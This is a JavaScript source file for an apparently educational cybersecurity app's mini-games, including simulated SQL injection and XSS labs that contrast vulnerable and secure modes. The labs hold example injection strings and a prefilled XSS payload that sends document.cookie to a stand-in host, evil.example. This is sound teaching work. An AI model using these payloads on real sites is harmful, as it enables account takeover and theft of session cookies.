/* Mini-games. Each game renders into a stage and reports a score. */
(function () {
  'use strict';
  const CSA = window.CSA;
  const I = CSA.icon;
  const { esc, $, $$, shuffle } = CSA;
  const X = () => CSA.extras;

  const GAMES = [
    { id: 'phish', icon: 'fish', name: 'Phish or Legit?', desc: 'Inspect emails, texts and DMs. Spot the scams.', color: '#fb923c', module: 'social' },
    { id: 'hats', icon: 'hat-glasses', name: 'Hat Sorter', desc: 'White, black, grey… sort hackers by their hat.', color: '#f472b6', module: 'hats' },
    { id: 'ports', icon: 'brain', name: 'Port Memory', desc: 'Match ports to services in a memory card game.', color: '#60a5fa', module: 'networking' },
    { id: 'firewall', icon: 'brick-wall-shield', name: 'Firewall Defender', desc: 'Allow good packets, block attacks — fast!', color: '#818cf8', module: 'secure-network' },
    { id: 'cipher', icon: 'lock-keyhole', name: 'Cipher Breaker', desc: 'Crack ROT13, Base64, Caesar, hex and more.', color: '#c084fc', module: 'crypto' },
    { id: 'password', icon: 'key-round', name: 'Password Showdown', desc: 'Which password is stronger? Trust the math.', color: '#facc15', module: 'passwords' },
    { id: 'osi', icon: 'layers-3', name: 'OSI Tower', desc: 'Stack the 7 layers in the right order.', color: '#38bdf8', module: 'networking' },
    { id: 'sqli', icon: 'database-zap', name: 'SQL Injection Lab', desc: 'Attack a simulated login, then fix it.', color: '#2dd4bf', module: 'web' },
    { id: 'xss', icon: 'file-code-2', name: 'XSS Lab', desc: 'See how injected scripts work — and how encoding stops them.', color: '#f87171', module: 'web' },
    { id: 'mix', icon: 'shuffle', name: 'Daily Mix', desc: '60-second interleaved quiz from every module.', color: '#34d399', module: null },
  ];
  CSA.GAMES = GAMES; CSA.GAME_COUNT = GAMES.length;

  function record(id, score, max) {
    const st = CSA.state(); const g = st.games[id] || { best: 0, plays: 0 };
    const pct = max ? Math.round((score / max) * 100) : score;
    const newBest = pct > g.best;
    g.plays++; g.best = Math.max(g.best, pct); g.last = CSA.today(); st.games[id] = g; CSA.save();
    const xp = Math.max(5, Math.round(pct / 5));
    CSA.addXP(xp, 'Game');
    if (pct >= 80) CSA.confetti();
    CSA.checkBadges();
    return { pct, newBest };
  }

  function endScreen(stage, id, score, max, extra) {
    const { pct, newBest } = record(id, score, max);
    const msg = pct === 100 ? 'Perfect score' : pct >= 80 ? 'Excellent work' : pct >= 50 ? 'Good job' : 'Keep practising: every mistake teaches you something.';
    stage.innerHTML = `<div class="center fade-in" style="padding:20px 0">
      <div class="empty-ic ${pct >= 80 ? 'good' : ''}">${I(pct >= 80 ? 'trophy' : pct >= 50 ? 'target' : 'sprout')}</div>
      <div class="big-score">${score} / ${max}</div><p class="muted">${pct}% ${newBest ? '· <b style="color:var(--warn)">New best!</b>' : ''}</p><h3>${msg}</h3>${extra || ''}
      <div class="choice-row"><button class="btn btn-primary" data-again>${I('rotate-ccw')}Play again</button><a class="btn btn-ghost" href="#/games">All games</a></div></div>`;
    $('[data-again]', stage).addEventListener('click', () => CSA.renderGame(document.getElementById('main'), id));
  }

  // ---------- Phish or Legit ----------
  function gamePhish(stage, hud) {
    const items = shuffle(X().phish).slice(0, 8); let i = 0; let score = 0;
    function show() {
      if (i >= items.length) return endScreen(stage, 'phish', score, items.length, '<p class="small muted">Rule: when a message creates urgency or asks for codes, passwords or money → verify through the official app or a known phone number.</p>');
      const m = items[i]; hud(`Message ${i + 1}/${items.length}`, `Score ${score}`);
      stage.innerHTML = `<div class="msg-card"><div class="msg-head"><span><b>From:</b> ${esc(m.from)}</span><span><b>Subject:</b> ${esc(m.subject)}</span></div>
        <div class="msg-body">${esc(m.body)}${m.link ? `\n\n<span class="msg-link" title="${esc(m.link)}">${esc(m.link)}</span>` : ''}</div></div>
        <div class="choice-row"><button class="btn btn-bad" data-a="1">${I('fish')}Phishing</button><button class="btn btn-good" data-a="0">${I('circle-check')}Legit</button></div><div id="fb"></div>`;
      $$('[data-a]', stage).forEach((b) => b.addEventListener('click', () => {
        const said = b.dataset.a === '1'; const ok = said === m.phish; if (ok) score++;
        CSA.beep(ok ? 'good' : 'bad');
        $$('[data-a]', stage).forEach((x) => { x.disabled = true; });
        $('#fb', stage).innerHTML = `<div class="feedback ${ok ? 'good' : 'bad'}"><b>${ok ? 'Correct!' : 'Not quite.'}</b> This one is <b>${m.phish ? 'phishing' : 'legitimate'}</b><ul>${m.flags.map((f) => `<li>${esc(f)}</li>`).join('')}</ul></div>
          <div class="choice-row"><button class="btn btn-primary" id="nx">Next${I('arrow-right')}</button></div>`;
        $('#nx', stage).addEventListener('click', () => { i++; show(); }); $('#nx', stage).focus();
      }));
    }
    show();
  }

  // ---------- Hat Sorter ----------
  function gameHats(stage, hud) {
    const items = shuffle(X().hats); let i = 0; let score = 0;
    function show() {
      if (i >= items.length) return endScreen(stage, 'hats', score, items.length);
      const s = items[i]; hud(`Scenario ${i + 1}/${items.length}`, `Score ${score}`);
      stage.innerHTML = `<p class="kicker">Who is this?</p><h3 style="margin-top:4px">${esc(s.s)}</h3>
        <div class="hat-grid">${X().hatTypes.map((h) => `<button class="hat-btn" data-h="${h.id}"><span class="hat-ic${h.color ? ' filled' : ''}" style="--hc:${h.color || 'var(--accent)'}">${I(h.icon)}</span>${esc(h.name)}</button>`).join('')}</div><div id="fb"></div>`;
      $$('[data-h]', stage).forEach((b) => b.addEventListener('click', () => {
        const ok = b.dataset.h === s.a; if (ok) score++; CSA.beep(ok ? 'good' : 'bad');
        const right = X().hatTypes.find((h) => h.id === s.a);
        $$('[data-h]', stage).forEach((x) => { x.disabled = true; if (x.dataset.h === s.a) x.style.borderColor = 'var(--good)'; });
        if (!ok) b.style.borderColor = 'var(--bad)';
        $('#fb', stage).innerHTML = `<div class="feedback ${ok ? 'good' : 'bad'}"><b>${ok ? 'Correct!' : 'It\'s the ' + right.name.toLowerCase() + '.'}</b> ${esc(s.why)}</div><div class="choice-row"><button class="btn btn-primary" id="nx">Next${I('arrow-right')}</button></div>`;
        $('#nx', stage).addEventListener('click', () => { i++; show(); }); $('#nx', stage).focus();
      }));
    }
    show();
  }

  // ---------- Port Memory ----------
  function gamePorts(stage, hud) {
    const pairs = shuffle(X().ports).slice(0, 8);
    const cards = shuffle(pairs.flatMap(([p, s]) => [{ k: p, t: String(p) }, { k: p, t: s }]));
    let open = []; let matched = 0; let moves = 0; let lock = false; const t0 = Date.now();
    stage.innerHTML = `<div class="mem-grid">${cards.map((c, i) => `<button class="mem-card" data-i="${i}" aria-label="card"><span class="mem-inner"><span class="mem-front">?</span><span class="mem-back">${esc(c.t)}</span></span></button>`).join('')}</div>`;
    const upd = () => hud(`Pairs ${matched}/${pairs.length}`, `Moves ${moves}`);
    upd();
    $$('.mem-card', stage).forEach((b) => b.addEventListener('click', () => {
      if (lock || b.classList.contains('open') || b.classList.contains('matched')) return;
      b.classList.add('open'); open.push(b);
      if (open.length === 2) {
        moves++; lock = true;
        const [a, c] = open; const ka = cards[a.dataset.i].k; const kc = cards[c.dataset.i].k;
        if (ka === kc) { setTimeout(() => { a.classList.add('matched'); c.classList.add('matched'); open = []; lock = false; matched++; upd(); CSA.beep('good');
          if (matched === pairs.length) { const secs = Math.round((Date.now() - t0) / 1000); const score = Math.max(1, Math.min(8, 8 - Math.max(0, moves - 10) / 2)); setTimeout(() => endScreen(stage, 'ports', Math.round(score), 8, `<p class="muted">${moves} moves in ${secs}s. Fewer moves = higher score.</p>`), 600); } }, 350); }
        else { setTimeout(() => { a.classList.remove('open'); c.classList.remove('open'); open = []; lock = false; upd(); }, 900); }
      }
    }));
  }

  // ---------- Firewall Defender ----------
  function gameFirewall(stage, hud) {
    const RULES = ['ALLOW tcp/443 (HTTPS) from anywhere', 'ALLOW tcp/80 (HTTP) from anywhere', 'ALLOW tcp/22 (SSH) only from 10.0.0.0/8 (office VPN)', 'DENY everything else (default deny)'];
    const mk = () => {
      const r = Math.random();
      const pubs = ['185.220.101.4', '45.155.205.99', '203.0.113.50', '198.51.100.7', '91.200.1.7'];
      const pub = pubs[(Math.random() * pubs.length) | 0]; const office = '10.0.' + ((Math.random() * 20) | 0) + '.' + ((Math.random() * 200 + 2) | 0);
      if (r < 0.22) return { src: pub, port: 443, proto: 'tcp', note: 'HTTPS request', allow: true };
      if (r < 0.36) return { src: pub, port: 80, proto: 'tcp', note: 'HTTP request', allow: true };
      if (r < 0.5) return { src: office, port: 22, proto: 'tcp', note: 'SSH from office', allow: true };
      if (r < 0.64) return { src: pub, port: 22, proto: 'tcp', note: 'SSH from internet', allow: false };
      if (r < 0.74) return { src: pub, port: 3389, proto: 'tcp', note: 'RDP attempt', allow: false };
      if (r < 0.84) return { src: pub, port: 3306, proto: 'tcp', note: 'MySQL from internet', allow: false };
      if (r < 0.92) return { src: pub, port: 445, proto: 'tcp', note: 'SMB probe', allow: false };
      return { src: pub, port: 23, proto: 'tcp', note: 'Telnet probe', allow: false };
    };
    let n = 0; const total = 15; let score = 0; let lives = 3; let tleft; let tick;
    function next() {
      clearInterval(tick);
      if (n >= total || lives <= 0) return endScreen(stage, 'firewall', score, total, lives <= 0 ? '<p class="muted">The attackers got through 3 times. Read the rules carefully and try again!</p>' : '');
      const p = mk(); n++; tleft = Math.max(4, 8 - Math.floor(n / 4));
      hud(`Packet ${n}/${total}`, `Score ${score} <span class="lives">${I('heart', 'life').repeat(lives)}${I('heart', 'life lost').repeat(3 - lives)}</span>`);
      stage.innerHTML = `<div class="rules">${RULES.map((r) => `<div>• ${esc(r)}</div>`).join('')}</div>
        <div class="timer-bar"><i id="tb" style="width:100%"></i></div>
        <div class="packet"><div><small>Source</small><br>${p.src}</div><div><small>Dest port</small><br>${p.port}</div><div><small>Proto</small><br>${p.proto}</div><div><small>Looks like</small><br>${esc(p.note)}</div></div>
        <div class="choice-row"><button class="btn btn-good" data-a="1">${I('circle-check')}Allow</button><button class="btn btn-bad" data-a="0">${I('ban')}Block</button></div><div id="fb"></div>`;
      const answer = (val) => {
        clearInterval(tick); $$('[data-a]', stage).forEach((x) => { x.disabled = true; });
        const ok = val === p.allow; if (ok) score++; else lives--; CSA.beep(ok ? 'good' : 'bad');
        const why = p.allow ? (p.port === 22 ? 'SSH from the office range (10.x) is allowed.' : 'Web traffic (80/443) is allowed for everyone.') : (p.port === 22 ? 'SSH from the public internet is not in the allow-list.' : `Port ${p.port} is not allowed — default deny wins.`);
        $('#fb', stage).innerHTML = `<div class="feedback ${ok ? 'good' : 'bad'}">${val === null ? '<b>Too slow.</b> ' : ''}<b>${ok ? 'Correct.' : 'Wrong.'}</b> ${why}</div>`;
        setTimeout(next, ok ? 900 : 1700);
      };
      $$('[data-a]', stage).forEach((b) => b.addEventListener('click', () => answer(b.dataset.a === '1')));
      const tb = $('#tb', stage); let left = tleft;
      tick = setInterval(() => { left -= 1; if (tb) tb.style.width = (left / tleft) * 100 + '%'; if (left <= 0) answer(null); }, 1000);
    }
    CSA.onLeave(() => clearInterval(tick));
    next();
  }

  // ---------- Cipher Breaker ----------
  function gameCipher(stage, hud) {
    const items = shuffle(X().ciphers).slice(0, 6); let i = 0; let score = 0; let hinted = false;
    function show() {
      if (i >= items.length) return endScreen(stage, 'cipher', score, items.length * 2, '<p class="small muted">2 points per puzzle, 1 if you used the hint. Tip: the Tools page has an encoder/decoder.</p>');
      const c = items[i]; hinted = false; hud(`Puzzle ${i + 1}/${items.length}`, `Points ${score}`);
      stage.innerHTML = `<p class="kicker">${esc(c.type)}</p><div class="packet" style="display:block;text-align:center;font-size:1.3rem;word-break:break-all">${esc(c.q)}</div>
        <div class="row" style="margin-top:16px;flex-wrap:nowrap"><input type="text" id="ans" placeholder="Your answer" autocomplete="off" autocapitalize="off"><button class="btn btn-primary" id="go">Check</button></div>
        <div class="row" style="margin-top:10px"><button class="btn-mini" id="hint">${I('lightbulb')}Hint (−1 point)</button><button class="btn-mini" id="skip">Skip</button></div><div id="fb"></div>`;
      const inp = $('#ans', stage); inp.focus();
      const check = () => {
        const norm = (s) => s.toLowerCase().replace(/[^a-z0-9{} ]/g, '').replace(/\s+/g, ' ').trim();
        if (norm(inp.value) === norm(c.a)) { score += hinted ? 1 : 2; CSA.beep('good'); $('#fb', stage).innerHTML = `<div class="feedback good"><b>Cracked:</b> "${esc(c.a)}"</div>`; setTimeout(() => { i++; show(); }, 1000); }
        else { CSA.beep('bad'); inp.classList.remove('shake'); void inp.offsetWidth; inp.classList.add('shake'); $('#fb', stage).innerHTML = `<div class="feedback bad">Not yet — try again${hinted ? '' : ' or take a hint'}.</div>`; }
      };
      $('#go', stage).addEventListener('click', check); inp.addEventListener('keydown', (e) => { if (e.key === 'Enter') check(); });
      $('#hint', stage).addEventListener('click', () => { hinted = true; $('#fb', stage).innerHTML = `<div class="feedback"><b>Hint:</b> ${esc(c.hint)}</div>`; });
      $('#skip', stage).addEventListener('click', () => { $('#fb', stage).innerHTML = `<div class="feedback bad">Answer: <b>${esc(c.a)}</b></div>`; setTimeout(() => { i++; show(); }, 1400); });
    }
    show();
  }

  // ---------- Password Showdown ----------
  function gamePassword(stage, hud) {
    const POOL = ['password123', 'P@ssw0rd!', 'Summer2025!', 'qwerty', 'iloveyou2', 'Tr0ub4dor&3', 'dragon1987', 'Monkey!!', 'letmein',
      'orbit-velvet-cactus-lantern', 'harbor tiger quartz meadow nova', 'kX9#vQ2!mL7@', 'tY7qL9vR2xM4zP8w', 'Ab1!', 'correct horse battery staple', 'aaaaaaaaaaaaaaaa', '1234567890123', 'Gw8$kz', 'purple-giraffe-77-rocket', 'Zx!9'];
    const rounds = []; const used = new Set();
    while (rounds.length < 8) {
      const a = POOL[(Math.random() * POOL.length) | 0]; const b = POOL[(Math.random() * POOL.length) | 0];
      if (a === b || used.has(a + b)) continue;
      const sa = CSA.pwStrength(a).bits; const sb = CSA.pwStrength(b).bits; if (Math.abs(sa - sb) < 8) continue;
      used.add(a + b); rounds.push([a, b, sa, sb]);
    }
    let i = 0; let score = 0;
    function show() {
      if (i >= rounds.length) return endScreen(stage, 'password', score, rounds.length, '<p class="small muted">Length and randomness beat clever symbol tricks. Common words, years and keyboard patterns are tried first by crackers.</p>');
      const [a, b, sa, sb] = rounds[i]; hud(`Round ${i + 1}/${rounds.length}`, `Score ${score}`);
      stage.innerHTML = `<p class="kicker center">Tap the STRONGER password</p><div class="pw-vs"><button class="pw-choice" data-w="0">${esc(a)}</button><button class="pw-choice" data-w="1">${esc(b)}</button></div><div id="fb"></div>`;
      $$('.pw-choice', stage).forEach((btn) => btn.addEventListener('click', () => {
        const pick = +btn.dataset.w; const win = sa > sb ? 0 : 1; const ok = pick === win; if (ok) score++; CSA.beep(ok ? 'good' : 'bad');
        $$('.pw-choice', stage).forEach((x) => { x.disabled = true; x.classList.add(+x.dataset.w === win ? 'right' : 'wrong'); });
        const ra = CSA.pwStrength(a); const rb = CSA.pwStrength(b);
        $('#fb', stage).innerHTML = `<div class="feedback ${ok ? 'good' : 'bad'}"><b>${ok ? 'Correct!' : 'Not this time.'}</b><ul><li><code>${esc(a)}</code>: ≈${ra.bits} bits — ${CSA.crackTime(ra.bits, 1e11)} offline${ra.warnings[0] ? ' · ' + esc(ra.warnings[0]) : ''}</li><li><code>${esc(b)}</code>: ≈${rb.bits} bits — ${CSA.crackTime(rb.bits, 1e11)} offline${rb.warnings[0] ? ' · ' + esc(rb.warnings[0]) : ''}</li></ul></div><div class="choice-row"><button class="btn btn-primary" id="nx">Next${I('arrow-right')}</button></div>`;
        $('#nx', stage).addEventListener('click', () => { i++; show(); }); $('#nx', stage).focus();
      }));
    }
    show();
  }

  // ---------- OSI Tower ----------
  function gameOsi(stage, hud) {
    const L = X().osi; let order = shuffle(L.map((n, i) => i)); while (order.every((v, i) => v === i)) order = shuffle(order);
    let sel = null; let moves = 0; const t0 = Date.now(); let tick;
    function render() {
      hud(`Moves ${moves}`, `${I('timer')}${Math.round((Date.now() - t0) / 1000)}s`);
      stage.innerHTML = `<p class="muted small">Tap two layers to swap them. Put <b>Layer 7 (Application) at the top</b> and <b>Layer 1 (Physical) at the bottom</b>. Hint: "All People Seem To Need Data Processing".</p>
        <div class="osi-list">${order.slice().reverse().map((li, pos) => `<div class="osi-item ${sel === li ? 'sel' : ''}" data-li="${li}" tabindex="0"><span class="osi-n">${7 - pos}</span><span class="grow">${esc(L[li])}</span><small class="muted">${esc(X().osiHints[li])}</small></div>`).join('')}</div>
        <div class="choice-row"><button class="btn btn-primary" id="chk">Check order</button></div><div id="fb"></div>`;
      $$('.osi-item', stage).forEach((el) => {
        const act = () => {
          const li = +el.dataset.li;
          if (sel === null) { sel = li; render(); return; }
          if (sel !== li) { const a = order.indexOf(sel); const b = order.indexOf(li); [order[a], order[b]] = [order[b], order[a]]; moves++; }
          sel = null; render();
        };
        el.addEventListener('click', act); el.addEventListener('keydown', (e) => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); act(); } });
      });
      $('#chk', stage).addEventListener('click', () => {
        const correct = order.filter((v, i) => v === i).length;
        if (correct === 7) { clearInterval(tick); const secs = Math.round((Date.now() - t0) / 1000); const score = Math.max(1, 7 - Math.max(0, Math.floor((secs - 30) / 15))); endScreen(stage, 'osi', score, 7, `<p class="muted">Solved in ${secs}s with ${moves} swaps. Faster = more points.</p>`); }
        else { CSA.beep('bad'); $('#fb', stage).innerHTML = `<div class="feedback bad">${correct}/7 layers are in the right place. Keep going!</div>`; }
      });
    }
    tick = setInterval(() => { const h = document.getElementById('h2'); if (h && document.contains(stage)) h.innerHTML = `${I('timer')}${Math.round((Date.now() - t0) / 1000)}s`; }, 1000);
    CSA.onLeave(() => clearInterval(tick));
    render();
  }

  // ---------- SQL injection lab (simulated mini SQL engine) ----------
  const USERS = [{ id: 1, username: 'admin', password: 'Xk9!rT2#qL', role: 'admin' }, { id: 2, username: 'alice', password: 'sunflower77', role: 'user' }, { id: 3, username: 'bob', password: 'hunter2', role: 'user' }];
  function sqlEval(where, row) {
    // tokenizer
    const toks = []; let i = 0;
    while (i < where.length) {
      const c = where[i];
      if (/\s/.test(c)) { i++; continue; }
      if (c === "'") { let j = i + 1; let s = ''; while (j < where.length) { if (where[j] === "'" && where[j + 1] === "'") { s += "'"; j += 2; continue; } if (where[j] === "'") break; s += where[j++]; } if (j >= where.length) throw new Error('unterminated quoted string'); toks.push({ t: 'str', v: s }); i = j + 1; continue; }
      if (/[0-9]/.test(c)) { let j = i; while (j < where.length && /[0-9]/.test(where[j])) j++; toks.push({ t: 'num', v: where.slice(i, j) }); i = j; continue; }
      if (/[a-zA-Z_]/.test(c)) { let j = i; while (j < where.length && /[a-zA-Z_0-9]/.test(where[j])) j++; const w = where.slice(i, j); const u = w.toUpperCase(); toks.push(['AND', 'OR', 'NOT', 'TRUE', 'FALSE'].includes(u) ? { t: u } : { t: 'id', v: w.toLowerCase() }); i = j; continue; }
      if (where.startsWith('<>', i) || where.startsWith('!=', i)) { toks.push({ t: 'op', v: '!=' }); i += 2; continue; }
      if (c === '=') { toks.push({ t: 'op', v: '=' }); i++; continue; }
      if (c === '(' || c === ')') { toks.push({ t: c }); i++; continue; }
      throw new Error(`syntax error near "${where.slice(i, i + 12)}"`);
    }
    let p = 0;
    const peek = () => toks[p]; const eat = (t) => { if (!toks[p] || toks[p].t !== t) throw new Error(`syntax error near "${toks[p] ? (toks[p].v || toks[p].t) : 'end of query'}"`); return toks[p++]; };
    const val = () => { const k = peek(); if (!k) throw new Error('syntax error at end of query'); if (k.t === 'str' || k.t === 'num') { p++; return k.v; } if (k.t === 'id') { p++; if (!(k.v in row)) throw new Error(`no such column: ${k.v}`); return String(row[k.v]); } if (k.t === 'TRUE') { p++; return '1'; } if (k.t === 'FALSE') { p++; return '0'; } throw new Error(`syntax error near "${k.v || k.t}"`); };
    const cmp = () => {
      if (peek() && peek().t === '(') { p++; const r = or(); eat(')'); return r; }
      if (peek() && peek().t === 'NOT') { p++; return !cmp(); }
      const a = val(); if (peek() && peek().t === 'op') { const op = toks[p++].v; const b = val(); return op === '=' ? a == b : a != b; } // eslint-disable-line eqeqeq
      return a !== '0' && a !== '';
    };
    const and = () => { let r = cmp(); while (peek() && peek().t === 'AND') { p++; const b = cmp(); r = r && b; } return r; };
    const or = () => { let r = and(); while (peek() && peek().t === 'OR') { p++; const b = and(); r = r || b; } return r; };
    const r = or(); if (p < toks.length) throw new Error(`syntax error near "${toks[p].v || toks[p].t}"`); return r;
  }

  function gameSqli(stage, hud) {
    hud('Simulated database', 'Nothing real is attacked');
    let found = new Set(); let secure = false;
    stage.innerHTML = `<div class="row"><label class="switch"><input type="checkbox" id="sec"> <span id="seclbl">Vulnerable mode (string concatenation)</span></label></div>
      <div class="grid grid-2" style="margin-top:14px"><div><div class="lab-form"><label>Username<input type="text" id="u" value="alice" autocomplete="off" autocapitalize="off"></label><label>Password<input type="text" id="pw" value="wrongpass" autocomplete="off" autocapitalize="off"></label><button class="btn btn-primary" id="login">Log in</button></div>
        <p class="small muted" style="margin-top:12px"><b>Goals:</b> (1) log in as <b>admin</b> without the password, (2) cause an <b>SQL error</b>, (3) switch on secure mode and watch the same attack fail.</p><div id="goals"></div></div>
        <div><b class="small">Query sent to the database:</b><div class="sql-view" id="q"></div><div id="res"></div></div></div>
      <details style="margin-top:14px"><summary class="small" style="cursor:pointer">Stuck? Show hints</summary><ul class="small"><li>The app puts your username between single quotes: <code>'...'</code>. What if your input contains a quote?</li><li><code>--</code> starts a comment in SQL: everything after it is ignored.</li><li>Try the username <code>admin' -- </code> or <code>' OR '1'='1' -- </code></li></ul></details>`;
    const draw = () => {
      $('#goals', stage).innerHTML = ['admin', 'error', 'blocked'].map((g, i) => `<div class="mission ${found.has(g) ? 'done' : ''}" style="padding:8px 12px">${I(found.has(g) ? 'circle-check' : 'circle')}${['Log in as admin without its password', 'Trigger an SQL syntax error', 'Block the attack with parameterized queries'][i]}</div>`).join('');
    };
    draw();
    $('#sec', stage).addEventListener('change', (e) => { secure = e.target.checked; $('#seclbl', stage).textContent = secure ? 'Secure mode (parameterized query)' : 'Vulnerable mode (string concatenation)'; });
    $('#login', stage).addEventListener('click', () => {
      const u = $('#u', stage).value; const pw = $('#pw', stage).value; const qEl = $('#q', stage); const res = $('#res', stage);
      if (secure) {
        qEl.innerHTML = `SELECT * FROM users WHERE username = <span class="param">?</span> AND password = <span class="param">?</span>\n<span class="cm">-- parameters sent separately: [${esc(JSON.stringify(u))}, ${esc(JSON.stringify(pw))}]</span>`;
        const row = USERS.find((r) => r.username === u && r.password === pw);
        const attack = /['"]|--|\bor\b/i.test(u + pw);
        res.innerHTML = row ? `<div class="feedback good">Logged in as <b>${esc(row.username)}</b> (correct credentials).</div>` : `<div class="feedback bad">Invalid username or password.${attack ? ' <b>Your injection was treated as plain text, so the attack was blocked.</b>' : ''}</div>`;
        if (attack && !row) { found.add('blocked'); }
      } else {
        const inner = `SELECT * FROM users WHERE username = '${u}' AND password = '${pw}'`;
        qEl.innerHTML = esc("SELECT * FROM users WHERE username = '") + `<span class="inj">${esc(u)}</span>` + esc("' AND password = '") + `<span class="inj">${esc(pw)}</span>` + esc("'");
        let where = inner.slice(inner.indexOf('WHERE') + 6);
        const ci = (() => { let q = false; for (let k = 0; k < where.length; k++) { if (where[k] === "'") q = !q; else if (!q && (where.startsWith('--', k) || where[k] === '#')) return k; } return -1; })();
        if (ci >= 0) { qEl.innerHTML += `\n<span class="cm">-- everything after "${esc(where[ci] === '#' ? '#' : '--')}" is a comment and ignored</span>`; where = where.slice(0, ci); }
        try {
          const rows = USERS.filter((r) => sqlEval(where, r));
          if (rows.length) {
            const r0 = rows[0];
            res.innerHTML = `<div class="feedback ${r0.password === pw && r0.username === u ? 'good' : 'bad'}">${r0.password === pw && r0.username === u ? '' : '<b>Injection worked.</b> '}Logged in as <b>${esc(r0.username)}</b> (role: ${esc(r0.role)}). The database returned ${rows.length} row(s).</div>
              <div class="table-wrap result-table"><table><tr><th>id</th><th>username</th><th>role</th></tr>${rows.map((r) => `<tr><td>${r.id}</td><td>${esc(r.username)}</td><td>${esc(r.role)}</td></tr>`).join('')}</table></div>`;
            if (r0.username === 'admin' && pw !== r0.password) found.add('admin');
          } else res.innerHTML = '<div class="feedback bad">Invalid username or password (0 rows returned).</div>';
        } catch (e) {
          res.innerHTML = `<div class="feedback bad"><b>SQL error:</b> ${esc(e.message)}<br><small>Attackers love detailed errors: they confirm injection is possible. Real apps should show a generic message.</small></div>`;
          found.add('error');
        }
      }
      draw();
      if (found.size === 3 && !stage.dataset.done) { stage.dataset.done = '1'; record('sqli', 3, 3); CSA.toast('SQL Injection Lab complete!', 'good', 'database-zap'); }
    });
  }

  // ---------- XSS lab ----------
  function gameXss(stage, hud) {
    hud('Simulated comment page', 'Scripts never actually run');
    let safe = false; let comments = ['Great article, thanks!'];
    const goals = new Set();
    stage.innerHTML = `<div class="row"><label class="switch"><input type="checkbox" id="sec"> <span id="seclbl">Vulnerable: innerHTML (no encoding)</span></label></div>
      <div class="grid grid-2" style="margin-top:14px"><div><label><b>Write a comment</b><textarea id="c" rows="3"><b>Bold</b> comment</textarea></label>
        <div class="row" style="margin-top:8px"><button class="btn btn-primary" id="post">Post comment</button><button class="btn-mini" id="ex1">Try: &lt;script&gt;</button><button class="btn-mini" id="ex2">Try: &lt;img onerror&gt;</button></div>
        <p class="small muted" style="margin-top:12px"><b>Goals:</b> (1) make a "script" run in vulnerable mode, (2) turn on encoding and see the same payload shown as harmless text.</p><div id="goals"></div></div>
        <div><b class="small">What other visitors see:</b><div class="xss-page" id="page"></div><b class="small" style="display:block;margin-top:10px">HTML the server sends:</b><div class="sql-view" id="src"></div></div></div>`;
    const danger = /<script\b|on\w+\s*=|javascript:/i;
    const draw = (justPosted) => {
      const enc = (s) => (safe ? esc(s) : s);
      const html = comments.map((c) => `<div class="cmt">${enc(c)}</div>`).join('\n');
      $('#src', stage).textContent = html;
      const page = $('#page', stage);
      // Render safely: strip all scripts/handlers even in "vulnerable" mode — we only SIMULATE execution.
      const tpl = document.createElement('template'); tpl.innerHTML = html;
      tpl.content.querySelectorAll('script, iframe, object, embed, link, meta, style, base, form').forEach((n) => n.replaceWith(document.createTextNode('[blocked ' + n.tagName.toLowerCase() + ']')));
      tpl.content.querySelectorAll('*').forEach((n) => { [...n.attributes].forEach((a) => { if (/^on/i.test(a.name) || /javascript:/i.test(a.value) || a.name === 'src' || a.name === 'href' || a.name === 'style') n.removeAttribute(a.name); }); });
      page.innerHTML = ''; page.appendChild(tpl.content);
      if (justPosted && !safe && danger.test(justPosted)) {
        goals.add('run');
        page.insertAdjacentHTML('beforeend', `<div class="xss-alert"><div><b>Simulated script execution</b><br>On a real vulnerable site, this code would now run in every visitor's browser, stealing cookies, faking forms or acting as them.<br><button class="btn btn-primary" style="margin-top:10px" id="okx">OK</button></div></div>`);
        $('#okx', page).addEventListener('click', () => { const a = $('.xss-alert', page); if (a) a.remove(); });
      }
      if (justPosted && safe && danger.test(justPosted)) goals.add('safe');
      $('#goals', stage).innerHTML = [['run', 'Make an injected script "run" (vulnerable mode)'], ['safe', 'Neutralize it with output encoding']].map(([g, t]) => `<div class="mission ${goals.has(g) ? 'done' : ''}" style="padding:8px 12px">${I(goals.has(g) ? 'circle-check' : 'circle')}${t}</div>`).join('');
      if (goals.size === 2 && !stage.dataset.done) { stage.dataset.done = '1'; record('xss', 2, 2); CSA.toast('XSS Lab complete!', 'good', 'file-code-2'); }
    };
    $('#sec', stage).addEventListener('change', (e) => { safe = e.target.checked; $('#seclbl', stage).textContent = safe ? 'Secure: textContent / HTML-encoded' : 'Vulnerable: innerHTML (no encoding)'; draw(); });
    $('#post', stage).addEventListener('click', () => { const v = $('#c', stage).value.slice(0, 500); if (!v.trim()) return; comments.push(v); if (comments.length > 6) comments.shift(); draw(v); });
    $('#ex1', stage).addEventListener('click', () => { $('#c', stage).value = "<script>fetch('https://evil.example/?c=' + document.cookie)</script>"; });
    $('#ex2', stage).addEventListener('click', () => { $('#c', stage).value = '<img src=x onerror="alert(document.cookie)">'; });
    draw();
  }

  // ---------- Daily Mix ----------
  function gameMix(stage, hud) {
    const qs = shuffle(CSA.content.quizzes).slice(0, 30); let i = 0; let score = 0; let left = 60; let tick;
    const end = () => { clearInterval(tick); endScreen(stage, 'mix', score, Math.max(score, Math.min(10, i)) || 1, `<p class="muted">You answered ${i} question(s) in 60 seconds. Mixed topics = interleaving, one of the strongest memory techniques.</p>`); };
    function show() {
      if (i >= qs.length) return end();
      const q = qs[i]; const m = CSA.moduleById(q.module);
      hud(`${I('timer')}${left}s`, `Score ${score}`);
      stage.innerHTML = `<div class="timer-bar"><i style="width:${(left / 60) * 100}%"></i></div><p class="kicker">${m ? esc(m.title) : ''}</p><div class="quiz-q">${q.q}</div>
        <div class="quiz-opts">${q.options.map((o, k) => `<button class="quiz-opt" data-k="${k}"><span class="quiz-letter">${'ABCDEFG'[k]}</span><span>${o}</span></button>`).join('')}</div>`;
      $$('.quiz-opt', stage).forEach((b) => b.addEventListener('click', () => {
        const ok = +b.dataset.k === q.answer; if (ok) score++; CSA.beep(ok ? 'good' : 'bad');
        b.classList.add(ok ? 'right' : 'wrong'); if (!ok) $$('.quiz-opt', stage)[q.answer].classList.add('right');
        $$('.quiz-opt', stage).forEach((x) => { x.disabled = true; });
        i++; setTimeout(show, ok ? 450 : 1300);
      }));
    }
    tick = setInterval(() => { left--; const bar = $('.timer-bar i', stage); if (bar) bar.style.width = (left / 60) * 100 + '%'; const h = document.getElementById('h1'); if (h) h.innerHTML = `${I('timer')}${left}s`; if (left <= 0) end(); }, 1000);
    CSA.onLeave(() => clearInterval(tick));
    show();
  }

